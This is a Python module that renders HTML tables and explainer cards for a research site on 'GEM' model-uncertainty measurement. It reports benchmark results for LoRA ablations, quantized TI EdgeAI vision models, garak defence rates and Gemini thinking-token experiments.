        [("Honest Counterexamples F37a-d (Theorems 62-64, 0-Res)", False), ("F37a Carbon low=0 thk on 24/24; F37b Helium GSM8K-041 dip (348->266); F37c 4/24 BPE IM/IMP VPIN >=0.665 despite 100% IMPOSSIBLE agreement; F37d 2 anchor 180s clips", True), ("342 sealed rows (264 hosted + 78 local), 0 blind timeouts, 0 overthinking reversals, 0 P15.2 violations (reproduce_results.py Check 12)", False)],
    ]
    return _render_table(["Entry 034 Complete Gemini 4 Quartet Tomography (342 Runs, Theorems 62-64)", "Measured Result", "Statistical Verification & Honest F37a-d Limits"], rows)


def _render_entry033_table() -> str:
    rows = [
        [("H33.3 Minimal-Context Ambiguity Surge (more+/less- vs Affect)", False), ("+65.62 per-turn thinking_tokens (95% CI [+25.9, +114.2]); local VPIN jumped 36.8x (0.0231 -> 0.8501)", True), ("PASS (Holm p = 0.0117, exact sign-flip p_raw = 0.0039); gemma4:e4b 1-Phi_4 jumped 4.7x (0.0855 -> 0.3991)", False)],
        [("T12 Zero-Scrollback Blind Provenance (Unseen Self vs qwen3.5:4b)", False), ("4/4 (100%) across Low, Medium, High, XHigh (A/B/A/B counterbalanced; 0/4 length confound: 422-586c vs 751c)", True), ("Per-turn T12 thinking scaled 236 -> 399 -> 797 -> 3,102 tok; Medium/High/XHigh flagged stylistic inference honestly", False)],
        [("H33.1 Helium 4-Tier Effort-Scaling Ladder (De-Accumulated Delta)", False), ("Low 47.5 > Medium 44.1 -> High 261.7 -> XHigh 475.0 tok/turn (Low vs XHigh AUROC = 1.0000, d' = 1.87)", True), ("FALSIFIED strict monotonicity (F36a step-cliff at High; XHigh - Low = +427.5 tok, Holm p = 0.0039)", False)],
        [("H33.2 Radical-Disclosure Second-Order Observer Effect (20 Pairs)", False), ("Informed - Blind: -32.95 thinking tok (p_holm = 0.2901), -19.2 words (p_holm = 0.1126), +0.1801 Swellmark R(w)", True), ("NULL after first-differencing cumulative --resume session counters (F36b); SHA-384 39256508..., P15.2 gamma_ID = 0", False)],
    ]
    return _render_table(["Entry 033 Gemini Helium 4-Tier Observer-Effect (52 Hosted + 22 Local Runs, Theorems 59-61)", "Measured Result", "Statistical Verification & Honest F36 Limits"], rows)


def _render_entry032_table() -> str:
    rows = [
        [("zoe-1/gemma4:e4b (Zoe-1 v3.0: 5 F16 LoRAs + Hard-Policy Wrapper, 6 garak probes)", False), ("48/50 defended (96.0%, BCa CI [88.0%, 100.0%]), 2 vuln hits, 0 empty; 1-Phi_4 0.8235 AUROC; lumen_voice ppl 99.49 -> 33.41 (F14 f16=0.9999), 8/8 SHA-384 bundle incl. voice_genome", True), ("H32B.2 PASS (5/15 Holm sig): beat gemma4 23:0 (p=4.0e-6), ministral 20:0 (2.7e-5), granite4 23:1 (3.9e-5), nemotron 17:0 (1.8e-4), qwen3.5 14:1 (0.0107)", False)],
        [("5-Vendor Stock Matrix (276 Total Verified Attempts, 0 Empty)", False), ("qwen3.5 35/50 (70.0%), nemotron-3 28/50 (56.0%), granite4 23/50 (46.0%), gemma4 18/42 (42.9%*), ministral-3 14/34 (41.2%*)", True), ("Entry 032B (SHA-384 9f06feca... + 0a06f73c...): 3 logged 360s CPU timeouts; fc51e152 replay 58/58 (0 false blanks, 42/42 retest)", False)],
        [("F35 5-Family Calibration Audit (C(5,2)=10 VPIN, 412 Pairs)", False), ("3/5 inverted < 0.50 (granite4 0.3382, nemotron-3 0.3506, gemma4 0.4722); 2/5 near-chance (qwen3.5 0.5829, ministral 0.5821); 0/5 >= 0.65", True), ("Mean stock 1-Phi_4 = 0.4652, 5-family VPIN = 0.4729 (strict-hash 0.4494); proves policy/CLR wrapping is mandatory", False)],
        [("Live Gemini 4 Neon & Carbon Effort Matrix (34 SHA-384 Events)", False), ("AGY-FACT-01: Carbon 0->216->713, Neon 96->152 tok | AGY-TRAP-02: Neon 375->5,955 (39.2x) vs Carbon med 5,930 (0.4% gap)", True), ("Strict Entry 015 / P15.2 boundary (SHA-384 90f680d2...): gamma_id_weights=0, logprobs_available=false, hidden_cot_text_exposed=false", False)],
    ]
    return _render_table(["Entry 032 & 032B NVIDIA garak (276 Attempts, 6 Models / 5 Vendors) & Gemini 4 Arm", "Measured Result", "Statistical Verification & P15.2 / F35 Boundary"], rows)


def _render_entry031_table() -> str:
    rows = [
        [("Arm 0: Stock tinyllama:1.1b (0 patched tensors)", False), ("HF100 acc 24/100, Brier 0.9938, AUROC 0.6228 (Phi_4 gap +0.0526); Fresh50 AUROC 0.6146; Traps 0/16", True), ("Pre-registered baseline (SEED = 20261231, SHA-384 e718d577...); 2/76 overconfident errors, 0/150 over-refusal", False)],
        [("Arm 1: Early L0..L5 CE LoRA (24 F16 tensors, 614K params)", False), ("HF100 acc 17/100 (-7 pp), Brier 0.8453, AUROC 0.5918; Fresh50 AUROC 0.5082; Traps 0/16", True), ("F34 Early Fracture confirmed: 0% trap learning, -7 pp accuracy drop, leaked raw <|system|> tags", False)],
        [("Arm 2: Mid L8..L13 CE LoRA (24 F16 tensors, 614K params)", False), ("HF100 acc 18/100, Brier 0.9513, AUROC 0.4776; Fresh50 AUROC 0.3683 (inverted); Traps 4/16", True), ("Highest 6-layer trap abstention (4/16) yet inverted single-pass 1 - Phi_4 sharpness below chance", False)],
        [("Arm 3: Surgical Late L16..L21 CE LoRA (24 F16 tensors)", False), ("HF100 acc 13/100, Brier 0.8457, AUROC 0.6083; Fresh50 AUROC 0.4918; Traps 2/16; 0/150 over-refusal", True), ("Best trained AUROC retention & 1.0000 F16 cosine survival (F14), yet 6 layers fell below 12-layer refusal floor", False)],
        [("Arm 4: Surgical Late L16..L21 + Theorem 56 Phi_4 Loss (24 F16)", False), ("HF100 acc 14/100, Brier 0.8638 (-0.1301 vs Stock, 95% CI [-0.247, -0.011]), AUROC 0.5980; Traps 2/16", True), ("0/4 Holm (honest falsification): F33 Sharpness Collapse shrank Phi_4 gap +0.0526 -> +0.0133 (Theorems 56-58 verified 0-res)", False)],
    ]
    return _render_table(["Entry 031 Iso-Budget Causal Layer-Band Arm (tinyllama:1.1b, 750 Untouched MCQ Runs + 24 Traps)", "Measured Result", "Statistical Verification & Honest Counterexamples (F33-F34)"], rows)


def _render_track_b_vision_block() -> str:
    rep = _read_track_b_vision_report()
    if rep is None:
        return _render_track_b_vision_table()
    sha25 = str(rep.get("report_sha384", ""))[:16]
    rep26 = _read_entry026_report()
    sha26 = str((rep26 or {}).get("report_sha384", "9052b54ef58f0bc5"))[:16]
    return (
        '<div id="track-b-status" class="rule3-strip mt-24">'
        '<article class="rule3-card accent-blue">'
        '<span class="rule3-kicker">Cross-Modal Takeaway · Text &amp; Speech</span>'
        '<h3 class="bench-num">0.9688 / 0.9588 AUROC</h3>'
        "<p>Entry 023 text VPIN (0.9688 vs Nature SE 0.6917) and Entry 025 Track A Voice ASR (0.9588, 1.0000 silence traps, 3/3 Holm PASS).</p>"
        "</article>"
        '<article class="rule3-card accent-black">'
        '<span class="rule3-kicker">Cross-Modal Takeaway · Non-Clinical Vision</span>'
        '<h3 class="bench-num">0.7809 vs 0.4671 Native</h3>'
        f"<p>Entry 025 Track B (N = 200, SHA-384 {esc(sha25)}...): Vision VPIN beats native 1 - Phi_4 by +31.38 pts (Holm p = 0.0020); clinical_action_authorized=False.</p>"
        "</article>"
        '<article class="rule3-card accent-pink">'
        '<span class="rule3-kicker">Cross-Modal Takeaway · Gov, Earth &amp; Protein Law</span>'
        '<h3 class="bench-num">0.9991 VPIN / 0.9992 1-Phi_4</h3>'
        f"<p>Entry 026 (15 checkpoints, SHA-384 {esc(sha26)}...): VPIN catches sharp hallucinations (Satellite 0.9991); 1 - Phi_4 catches uniform noise collapse (ProtBERT 0.9992, F25); bandpass catches weather faults (F24).</p>"
        "</article>"
        "</div>"
    )


def _render_field_guide_section() -> str:
    pills = "".join(
        f'<button type="button" class="filter-pill{" is-active" if idx == 0 else ""}" '
        f'data-fg-filter="{esc(key)}" data-fg-summary="{esc(summary)}" '
        f'aria-pressed="{"true" if idx == 0 else "false"}">{esc(label)}</button>'
        for idx, (key, label, summary) in enumerate(FIELD_GUIDE_DOMAINS)
    )
    cards_html: list[str] = []
    for item in SCIENTIFIC_FIELD_GUIDE:
        domains_str = " ".join(item["domains"])  # type: ignore[arg-type]
        accent = str(item["accent"])
        jumps = "".join(
            f'<button type="button" class="model-jump-btn" data-jump-entry="{esc(e)}">Entry {esc(e)}</button>'
            for e in item["entries"]  # type: ignore[attr-defined]
        ) + "".join(
            f'<button type="button" class="model-jump-btn is-ce" data-jump-ce="{esc(c)}">{esc(c)}</button>'
            for c in item["ces"]  # type: ignore[attr-defined]
        ) + f'<a class="model-jump-btn" href="{esc(str(item["hf_url"]))}" target="_blank" rel="noopener noreferrer">HF Model Card</a>'
        cards_html.append(
            f'<article class="fg-card gem-col-{esc(accent)}" data-fg-id="{esc(str(item["id"]))}" data-fg-domains="{esc(domains_str)}">'
            '<div class="model-card-head">'
            f'<span class="model-cat-badge gem-badge-{esc(accent)}">{esc(str(item["domain_badge"]))}</span>'
            "</div>"
            f'<h3 class="model-name">{esc(str(item["name"]))}</h3>'
            '<dl class="fg-meta">'
            f'<div class="fg-row"><dt>Built by</dt><dd>{esc(str(item["built_by"]))}</dd></div>'
            f'<div class="fg-row"><dt>Where used</dt><dd>{esc(str(item["where_used"]))}</dd></div>'
            f'<div class="fg-row"><dt>Silent hazard</dt><dd>{esc(str(item["silent_hazard"]))}</dd></div>'
            f'<div class="fg-row"><dt>GEM measured</dt><dd class="fg-receipt">{esc(str(item["gem_receipt"]))}</dd></div>'
            "</dl>"
            f'<div class="model-card-links">{jumps}</div>'
            "</article>"
        )
    ti_hf_base = "https://huggingface.co/TexasInstruments"
    ti_catalog_table = _render_table(
        ["#", "Official TI EdgeAI HF Repo", "Task", "TI Model ID(s)", "Entry 028 & 028B Status"],
        [
            [("1", True), ("TexasInstruments/ResNet-Classification", True), ("ImageNet-1K", False), ("cl-mh6001", True), ("Executed FP32 + INT8 (600 runs; 0.0 pp INT8 drift; 0.9475 VPIN)", False)],
            [("2", True), ("TexasInstruments/MobileNetV3-Classification", True), ("ImageNet-1K", False), ("cl-mh6025", True), ("Executed FP32 + INT8 + 2 Fix Ablations (1,200 runs; +25.0 pp per-channel recovery)", False)],
            [("3", True), ("TexasInstruments/ConvNeXt-Classification", True), ("ImageNet-1K", False), ("cl-mh6034", True), ("Executed FP32 + INT8 (600 runs; 0.0 pp INT8 drift; 0.9206 VPIN)", False)],
            [("4", True), ("TexasInstruments/ViT-Classification", True), ("ImageNet-1K", False), ("cl-mh6030", True), ("Executed FP32 + INT8 + 2 Fix Ablations (1,200 runs; 86.0% FP32; 80.0% per-channel)", False)],
            [("5", True), ("TexasInstruments/DINO-Classification", True), ("ImageNet-1K", False), ("cl-mh6016", True), ("Executed FP32 + INT8 + 2 Fix Ablations (1,200 runs; 74.0% -> 77.5% per-channel)", False)],
            [("6", True), ("TexasInstruments/DINOv2-Classification", True), ("ImageNet-1K", False), ("cl-mh6010", True), ("Executed FP32 + INT8 + 2 Fix Ablations (1,200 runs; 87.5% FP32; 81.5% -> 85.0%)", False)],
            [("7", True), ("TexasInstruments/YOLO26-Detection", True), ("COCO-80", False), ("od-mh8015, od-mh8016", True), ("Executed yolo26n & yolo26s (300 runs; YOLO26s #1 at 0.626 F1, 0/50 traps)", False)],
            [("8", True), ("TexasInstruments/YOLOX-Detection", True), ("COCO-80", False), ("od-mh8010, od-mh8011", True), ("Executed yolox_tiny & yolox_s + 3-way Fix Audit (900 runs; +6.6 to +9.4 F1 fix)", False)],
            [("9", True), ("TexasInstruments/DETR-Detection", True), ("COCO-80", False), ("od-mh8045", True), ("Executed detr_resnet50 (150 runs; 0.537 F1@0.50; 0/50 dead-camera traps)", False)],
            [("10", True), ("TexasInstruments/RT-DETRv2-Detection", True), ("COCO-80", False), ("od-mh8056", True), ("Executed rtdetrv2_s + 5-way Mitigation (150 runs; 26/50 -> 0/50 phantom fix)", False)],
            [("11", True), ("TexasInstruments/RTMDet-Detection", True), ("COCO-80", False), ("od-mh8020, od-mh8021", True), ("Cataloged (OpenMMLab .pth checkpoint requires external mmdet/mmcv exporter)", False)],
            [("12", True), ("TexasInstruments/YOLOv8-Detection", True), ("COCO-80", False), ("od-mh8000, od-mh8002", True), ("Cataloged (requires external Ultralytics AGPL .pt checkpoint export)", False)],
            [("13", True), ("TexasInstruments/YOLO11-Detection", True), ("COCO-80", False), ("od-mh8012, od-mh8013", True), ("Cataloged (TI .onnx.link points to external Ultralytics .pt archive)", False)],
            [("14", True), ("TexasInstruments/DEIMv2-Detection", True), ("COCO-80", False), ("od-mh8069, od-mh8070", True), ("Cataloged (requires external Intellindust DEIMv2 source repository clone)", False)],
            [("15", True), ("TexasInstruments/RF-DETR-Detection", True), ("COCO-80", False), ("od-mh8062, od-mh8064", True), ("Cataloged (requires external rfdetr Python exporter package)", False)],
            [("16", True), ("TexasInstruments/Deformable-DETR-Detection", True), ("COCO-80", False), ("od-mh8049", True), ("Cataloged (requires external fundamentalvision custom CUDA/C++ ops)", False)],
        ],
    )
    ti_int8_table = _render_table(
        ["TI QDQ INT8 Variant (N = 300)", "FP32 Top-1 (Phi_4)", "Per-Tensor INT8", "Per-Channel INT8 Fix", "Size & Drift Law"],
        [
            [("ti_resnet50 (cl-mh6001)", True), ("81.0% (0.830)", True), ("81.0% (0.821)", True), ("0.0 pp drift (baseline intact)", False), ("25.8 MB; 0/100 dead-camera traps", True)],
            [("ti_convnext_tiny (cl-mh6034)", True), ("85.0% (0.629)", True), ("85.0% (0.545)", True), ("0.0 pp drift (-0.084 Phi_4 shift)", False), ("29.2 MB; 0/100 dead-camera traps", True)],
            [("ti_mobilenetv3 (cl-mh6025)", True), ("83.5% (0.619)", True), ("54.0% (-29.5 pp, F26)", True), ("79.0% (+25.0 pp, Phi_4 0.541)", True), ("6.0 MB; mixed excl. regressed 51.5% (F27)", True)],
            [("ti_vit_b16 (cl-mh6030)", True), ("86.0% (0.805)", True), ("79.5% (-6.5 pp, Phi_4 0.599)", True), ("80.0% (+0.5 pp, Phi_4 0.613)", True), ("88.1 MB; zero-label -0.206 Phi_4 alert", True)],
            [("ti_dino_vits16 (cl-mh6016)", True), ("83.0% (0.841)", True), ("74.0% (-9.0 pp, Phi_4 0.784)", True), ("77.5% (+3.5 pp, Phi_4 0.791)", True), ("24.3 MB; 0/100 dead-camera traps", True)],
            [("ti_dinov2_vits14 (cl-mh6010)", True), ("87.5% (0.881)", True), ("81.5% (-6.0 pp, Phi_4 0.813)", True), ("85.0% (+3.5 pp, Phi_4 0.817)", True), ("24.7 MB; mixed excl. 82.5% (F27)", True)],
        ],
    )
    ti_catalog_drawer = dm_drawer(
        "Complete 16/16 TI EdgeAI Catalog, 6 INT8 Variants & Live Hugging Face Discussions",
        "<p>Covers all <strong>16/16</strong> official <code>TexasInstruments</code> Hugging Face ModelZoo repositories (10 executed in the Field Guide plus 6 cataloged external-exporter detection repositories), all <strong>6</strong> static QDQ INT8 calibration rows, <code>YOLO26s</code> (<code>0.626</code> F1@0.50, <code>0/50</code> traps), and the <strong>3</strong> live Hugging Face upstream discussions recorded in OMR commit <code>7519f15</code> (sealed in <code>evidence/entry028_ti_fixes_ablation_v1.json</code>, SHA-384 <code>90e74d6a...</code>; <code>docs/TI_EDGEAI_UPSTREAM_FIX_PACKET.md</code>; <code>media/entry028_ti_edgeai_scorecard.svg</code>).</p>"
        + ti_catalog_table
        + '<h4 class="mt-20">All 6 Static QDQ INT8 Calibration Variants (Track 3 &amp; 3B)</h4>'
        + ti_int8_table
        + '<div class="cta-row mt-14">'
        f'<a class="dm-outline-pill" href="{esc(ti_hf_base)}/YOLOX-Detection/discussions/1" target="_blank" rel="noopener noreferrer">HF Discussion: YOLOX #1</a>'
        f'<a class="dm-outline-pill" href="{esc(ti_hf_base)}/RT-DETRv2-Detection/discussions/1" target="_blank" rel="noopener noreferrer">HF Discussion: RT-DETRv2 #1</a>'
        f'<a class="dm-outline-pill" href="{esc(ti_hf_base)}/MobileNetV3-Classification/discussions/1" target="_blank" rel="noopener noreferrer">HF Discussion: MobileNetV3 #1</a>'
        '<button type="button" class="dm-outline-pill" data-jump-bench="entry028">Entry 028 Benchmark Table</button>'
        '<button type="button" class="dm-outline-pill" data-jump-entry="028">Open Entry 028 Dossier</button>'
        "</div>",
        meta="16/16 Repos · 6 INT8 · 3 HF Discussions",
        hid="ti-catalog",
    )
    return band(
        f'<span class="section-heading-row">{_gem_logo_svg(22)}<span>Real-World Scientific, Public-Sector &amp; TI EdgeAI Field Guide ({len(SCIENTIFIC_FIELD_GUIDE)} Models)</span></span>',
        "Deployment context, silent sensor or quantization hazards, and verified GEM receipts across 15 public-sector models and 10 Texas Instruments EdgeAI ONNX repositories (Entries 026 & 028).",
        '<div id="field-guide-lab" data-reveal>'
        '<div class="dm-pub-head">'
        '<p id="fg-domain-note" class="fg-domain-note">' + esc(FIELD_GUIDE_DOMAINS[0][2]) + "</p>"
        f'<span id="fg-count" class="dm-quiet-count" aria-live="polite">{len(SCIENTIFIC_FIELD_GUIDE)} of {len(SCIENTIFIC_FIELD_GUIDE)} models</span>'
        "</div>"
        f'<div class="dm-pill-strip" role="group" aria-label="Filter {len(SCIENTIFIC_FIELD_GUIDE)} scientific and TI EdgeAI models by real-world domain">{pills}</div>'
        f'<div class="fg-grid">{"".join(cards_html)}</div>'
        '<div class="cta-row mt-24">'
        '<button type="button" class="dm-outline-pill" data-jump-bench="entry028">Inspect Entry 028 TI Benchmarks</button>'
        '<button type="button" class="dm-outline-pill" data-jump-bench="entry026">Inspect Entry 026 Gov/Sci Benchmarks</button>'
        f'<a class="dm-outline-pill" href="#model-registry">Browse All {len(MODELS)} Models</a>'
        "</div>"
        + ti_catalog_drawer
        + "</div>",
        "field-guide",
    )


def _render_how_it_works_section() -> str:
    steps_html = (
        '<div class="how-steps-grid" data-reveal>'
        '<article class="how-step-card accent-blue">'
        '<span class="rule3-kicker">Step 01 · Single-Model Sharpness</span>'
        "<h3>Measure How Spread Out Confidence Is</h3>"
        "<p>Every model assigns probabilities to competing answers. GEM counts options clearing cutoff <code>A_tau</code> and scores whether confidence peaks on one answer or stays flat (<code>1 - Phi_4</code>).</p>"
        '<p class="how-step-note"><strong>Best for:</strong> Honest uniform uncertainty on out-of-domain noise (ProtBERT proteins: 0.9992 AUROC; single-pass STEM screening).</p>'
        "</article>"
        '<article class="how-step-card accent-black">'
        '<span class="rule3-kicker">Step 02 · Cross-Family Disagreement</span>'
        "<h3>Compare Independent Model Families</h3>"
        "<p>One model can be sharply confident yet wrong on blank cameras, silent audio, or myths. <code>VPIN</code> compares answers across distinct model families without needing target logprobs.</p>"
        '<p class="how-step-note"><strong>Best for:</strong> Confident blind guesses (ESA Satellite: 0.9991; Text: 0.9688; Voice ASR: 0.9588; TI EdgeAI: 0.9475).</p>'
        "</article>"
        '<article class="how-step-card accent-pink">'
        '<span class="rule3-kicker">Step 03 · Bounded Containment</span>'
        "<h3>Stay Silent When Safe, Quarantine When Split</h3>"
        "<p>When families agree, <code>NO_TRADE</code> stays silent so right answers pass untouched. When families split or sensors fail, dominator firewalls isolate tainted claims (0/10 observer violations).</p>"
        '<p class="how-step-note"><strong>Best for:</strong> Cutting multi-turn cascades (-83.3% to -100%) while logging every honest failure openly across all 36 counterexamples (<code>F1-F36</code>).</p>'
        "</article>"
        "</div>"
    )
    filtration_svg = (
        '<svg class="omr-filtration-svg" viewBox="0 0 720 76" role="img" aria-label="Symmetric filtration schematic connecting Phi_4 sharpness, mesoscopic bandpass [tau_min, tau_max], cross-family VPIN, and bounded containment C0, C1, C2" xmlns="http://www.w3.org/2000/svg">'
        '<rect x="8" y="14" width="156" height="48" rx="12" fill="#14161D" stroke="#60A5FA" stroke-width="1.2"/>'
        '<text x="86" y="34" text-anchor="middle" fill="#F8F9FA" font-size="11.5" font-family="ui-monospace, monospace">1 - Phi_4</text>'
        '<text x="86" y="50" text-anchor="middle" fill="#9AA0A6" font-size="9.5" font-family="system-ui, sans-serif">Single-model spread</text>'
        '<line x1="164" y1="38" x2="196" y2="38" stroke="#475569" stroke-width="1.4"/>'
        '<rect x="196" y="14" width="156" height="48" rx="12" fill="#14161D" stroke="#E5E7EB" stroke-width="1.2"/>'
        '<text x="274" y="34" text-anchor="middle" fill="#F8F9FA" font-size="11.5" font-family="ui-monospace, monospace">[tau_min, tau_max]</text>'
        '<text x="274" y="50" text-anchor="middle" fill="#9AA0A6" font-size="9.5" font-family="system-ui, sans-serif">Lipschitz bandpass</text>'
        '<line x1="352" y1="38" x2="384" y2="38" stroke="#475569" stroke-width="1.4"/>'
        '<rect x="384" y="14" width="156" height="48" rx="12" fill="#14161D" stroke="#F472B6" stroke-width="1.2"/>'
        '<text x="462" y="34" text-anchor="middle" fill="#F8F9FA" font-size="11.5" font-family="ui-monospace, monospace">VPIN</text>'
        '<text x="462" y="50" text-anchor="middle" fill="#9AA0A6" font-size="9.5" font-family="system-ui, sans-serif">Cross-family split</text>'
        '<line x1="540" y1="38" x2="572" y2="38" stroke="#475569" stroke-width="1.4"/>'
        '<circle cx="596" cy="38" r="16" fill="#111827" stroke="#60A5FA" stroke-width="1.3"/>'
        '<text x="596" y="42" text-anchor="middle" fill="#BFDBFE" font-size="10.5" font-family="ui-monospace, monospace">C0</text>'
        '<line x1="612" y1="38" x2="626" y2="38" stroke="#475569" stroke-width="1.3"/>'
        '<circle cx="642" cy="38" r="16" fill="#111827" stroke="#E5E7EB" stroke-width="1.3"/>'
        '<text x="642" y="42" text-anchor="middle" fill="#E5E7EB" font-size="10.5" font-family="ui-monospace, monospace">C1</text>'
        '<line x1="658" y1="38" x2="672" y2="38" stroke="#475569" stroke-width="1.3"/>'
        '<circle cx="688" cy="38" r="16" fill="#111827" stroke="#F472B6" stroke-width="1.3"/>'
        '<text x="688" y="42" text-anchor="middle" fill="#FBCFE8" font-size="10.5" font-family="ui-monospace, monospace">C2</text>'
        "</svg>"
    )
    law_strip = (
        '<div class="primer-law-strip">'
        '<div class="primer-law-copy">'
        '<span class="rule3-kicker">Why Both Signals Matter · Complementarity Law (F25)</span>'
        "<h3>Single-model sharpness and cross-family VPIN cover each other&apos;s blind spots</h3>"
        "<p>Cross-family <code>VPIN</code> catches high-confidence hallucinations (MedGemma 91.5% blank-image guesses, Whisper 80% silence phantoms, SigLIP 68% lens-cap traps), while single-model <code>1 - Phi_4</code> catches cases where every peer collapses honestly to uniform uncertainty (ProtBERT vs. ESM-2 random protein noise, F25).</p>"
        "</div>"
        + filtration_svg
        + '<div class="cta-row">'
        '<a class="dm-outline-pill" href="#sec-paper-reader">Read Paper &amp; Proofs</a>'
        '<a class="dm-outline-pill" href="#sec-benchmarks">Inspect Benchmarks</a>'
        '<a class="dm-outline-pill" href="#sec-field-guide">Field Guide (25 Models)</a>'
        '<a class="dm-outline-pill" href="#ev-counterexamples">Counterexamples (32)</a>'
        "</div>"
        "</div>"
    )
    return band(
        f'<span class="section-heading-row">{_gem_logo_svg(22)}<span>How GEM &amp; Operational Metacognition Work</span></span>',
        "Direct guide to the three measurements used throughout the benchmarks below, so every chart and table makes sense on first reading.",
        steps_html + law_strip,
        "how-it-works",
    )


def body_research(ctx: Ctx) -> str:
    hero = (
        '<section class="dm-ed-hero" aria-label="Operational Metacognition Research">'
        '<div class="dm-ed-hero-inner">'
        '<div class="dm-ed-hero-stage">'
        '<h1 class="dm-ed-title">Research</h1>'
        '<p class="dm-subpage-sub">Pre-registered probability optics, enterprise AI security proofs, and federal/earth-science benchmarks across 62 models (including US Federal NOAA, NASA SMD, ESA Sentinel-2, and TI EdgeAI ONNX). Read every proof, table, and entry right here on site.</p>'
        "</div>"
        '<div class="dm-ed-jump-links">'
        '<a class="dm-pill-white" href="#sec-paper-reader">Read featured paper</a>'
        '<a class="dm-pill-ghost" href="#model-registry">Explore 62 models</a>'
        f'<a class="dm-pill-ghost" href="{esc(PAPERS_HUB)}/" target="_blank" rel="noopener noreferrer">Full Papers Library (47)</a>'
        "</div>"
        "</div>"
        "</section>"
    )

    # Section: AI Categories (3x3 Interactive Rule-of-3 Grid) & Hugging Face-Style Model Research Registry
    cat_row_1 = '<div class="grid-3">' + "".join([
        card(
            "Dense Transformers (14)",
            "Open-weight causal and sparse-MoE transformers from 268M to 30B across Google Gemma, Mistral, Microsoft Phi-4, IBM Granite, Alibaba Qwen, OpenAI-OSS, and TinyLlama.",
            '<p class="band-desc mb-0"><code>gemma4:26b</code>, <code>ministral-3:8b</code>, <code>phi4:14b</code>, <code>qwen3.5:4b</code></p>',
            code="01 · Blue · Transformers",
            accent="blue",
            cat_trigger="dense",
            cat_cue="Filter 14 dense models",
        ),
        card(
            "State-Space / Mamba-2 SSM (1)",
            "Zero-lineage non-Transformer recurrent state-space hybrid evaluated under strict Holm-Bonferroni controls against Length-Matched Placebo.",
            '<p class="band-desc mb-0"><code>nemotron-3-nano:4b</code> (4.0B Q4_K_M; pre-run 30B-A3B OOM boundary logged)</p>',
            code="02 · Black · Mamba-2 SSM",
            accent="black",
            cat_trigger="ssm",
            cat_cue="Filter Mamba-2 SSM",
        ),
        card(
            "Closed-Cloud Black-Box APIs (4)",
            "Commercial endpoints exposing zero target logprobs and zero weights, probed via blind cross-family steering and hidden thinking-dropout monitors.",
            '<p class="band-desc mb-0"><code>gemini-3.5-flash-lite</code>, <code>gemini-3-flash-preview</code>, <code>deepseek-v4-pro</code>, <code>deepseek-flash</code></p>',
            code="03 · Pink · Closed Cloud",
            accent="pink",
            cat_trigger="cloud",
            cat_cue="Filter 4 cloud endpoints",
        ),
    ]) + "</div>"

    cat_row_2 = '<div class="grid-3 mt-20">' + "".join([
        card(
            "Speech ASR & Bioacoustics (5)",
            "Seq2seq Whisper and Moonshine encoders paired against pure-CTC Wav2Vec2 across SNR cliffs plus MIT AudioSet AST explicit null-class bioacoustics.",
            '<p class="band-desc mb-0"><code>faster-whisper-base.en</code>, <code>wav2vec2-base-960h</code>, <code>moonshine-base</code>, <code>MIT/ast</code></p>',
            code="04 · Pink · Speech & Audio",
            accent="pink",
            cat_trigger="voice",
            cat_cue="Filter 5 audio models",
        ),
        card(
            "Embeddings & Non-Clinical Vision (3 + 4)",
            "Three sealed text bi-encoders for offline topical RAG (0.9987 AUROC vs F11) plus four Entry 025 Track B non-clinical vision architectures across 200 MedMNIST/VQA scans (clinical_action_authorized=False).",
            '<p class="band-desc mb-0"><code>embeddinggemma:latest</code>, <code>medgemma2:latest</code>, <code>pubmed-clip-vit-base-patch32</code></p>',
            code="05 · Blue · Embeddings & Vision",
            accent="blue",
            cat_trigger="vision",
            cat_cue="Filter vision models",
        ),
        card(
            "LoRA & Weight-Space Patching (5)",
            "Pure-NumPy rank-8 Q8_0 edge adapters and mixed-precision Q4_0 + F16 GGUF patchers curing Q4_0 quantization erasure (F14) and unseen MCQ over-refusal.",
            '<p class="band-desc mb-0"><code>functiongemma:latest</code>, <code>gem-functiongemma:latest</code>, <code>gem-tinyllama-f16lora-v2</code></p>',
            code="06 · Black · LoRA Patched",
            accent="black",
            cat_trigger="lora",
            cat_cue="Filter 5 LoRA models",
        ),
    ]) + "</div>"

    cat_row_3 = '<div class="grid-3 mt-20">' + "".join([
        card(
            "Satellite & Marine/Sky Vision (6)",
            "ESA Sentinel-2 EuroSAT land-cover classifiers (ConvNeXt, Swin, ResNet-50, ViT), US Federal NOAA Coral Bleaching ViT, and Weather Sky SigLIP tested on cloud/static camera traps.",
            '<p class="band-desc mb-0"><code>Studentrnt/convnext</code>, <code>Haifald/vit-eurosat</code>, <code>NMFS-OSI/noaa-esd-coral</code></p>',
            code="07 · Blue · Satellite & NOAA",
            accent="blue",
            cat_trigger="earth",
            cat_cue="Filter satellite & sky models",
        ),
        card(
            "Probabilistic Weather Time-Series (2)",
            "Tokenized 4,096-bin softmax atmospheric forecasting evaluated on 100 Open-Meteo ERA5 hourly temperature windows and 50 flatline, white-noise, and impulse-spike sensor faults (F24).",
            '<p class="band-desc mb-0"><code>amazon/chronos-t5-tiny</code>, <code>amazon/chronos-t5-small</code> (two-sided bandpass law)</p>',
            code="08 · Black · Weather Forecasting",
            accent="black",
            cat_trigger="earth",
            cat_cue="Filter weather forecasters",
        ),
        card(
            "Space, Climate & Protein LMs (6)",
            "NASA SMD space-science encoders, ETH Zurich ClimateBERT, Technical University of Munich ProtBERT, and EvolutionaryScale ESM-2 8M/35M protein models probed on OOD noise (F25).",
            '<p class="band-desc mb-0"><code>nasa-smd-ibm-v0.1</code>, <code>climatebert</code>, <code>Rostlab/prot_bert</code>, <code>esm2_t12_35M</code></p>',
            code="09 · Pink · Gov & Bio Science",
            accent="pink",
            cat_trigger="science",
            cat_cue="Filter science & protein LMs",
        ),
    ]) + "</div>"

    model_cards_html: list[str] = []
    for mid, name, vendor, cat, cat_lbl, accent, modality, entries, ces, role, findings in MODELS:
        where_used = MODEL_WHERE_USED.get(mid, "General-purpose open-weight language reasoning, verification, and local evaluation benchmarks.")
        jump_btns = "".join(
            f'<button type="button" class="model-jump-btn" data-jump-entry="{esc(e)}">Entry {esc(e)}</button>'
            for e in entries
        ) + "".join(
            f'<button type="button" class="model-jump-btn is-ce" data-jump-ce="{esc(c)}">{esc(c)}</button>'
            for c in ces
        )
        model_cards_html.append(
            f'<article class="model-card gem-col-{esc(accent)}" data-model-cat="{esc(cat)}" data-model-id="{esc(mid)}">'
            '<div class="model-card-head">'
            f'<span class="model-vendor">{esc(vendor)}</span>'
            f'<span class="model-cat-badge gem-badge-{esc(accent)}">{esc(cat_lbl)}</span>'
            "</div>"
            f'<h3 class="model-name">{esc(name)}</h3>'
            f'<p class="model-modality">{esc(modality)}</p>'
